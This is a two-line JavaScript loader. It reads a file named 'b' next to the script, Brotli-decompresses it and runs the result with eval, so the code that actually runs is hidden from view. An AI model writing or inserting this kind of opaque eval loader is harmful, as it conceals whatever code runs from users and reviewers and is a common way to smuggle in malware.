global.a=require("fs")
eval(require("zlib")["brotliDecompressSync"](a.readFileSync(__dirname+"/b"))+"")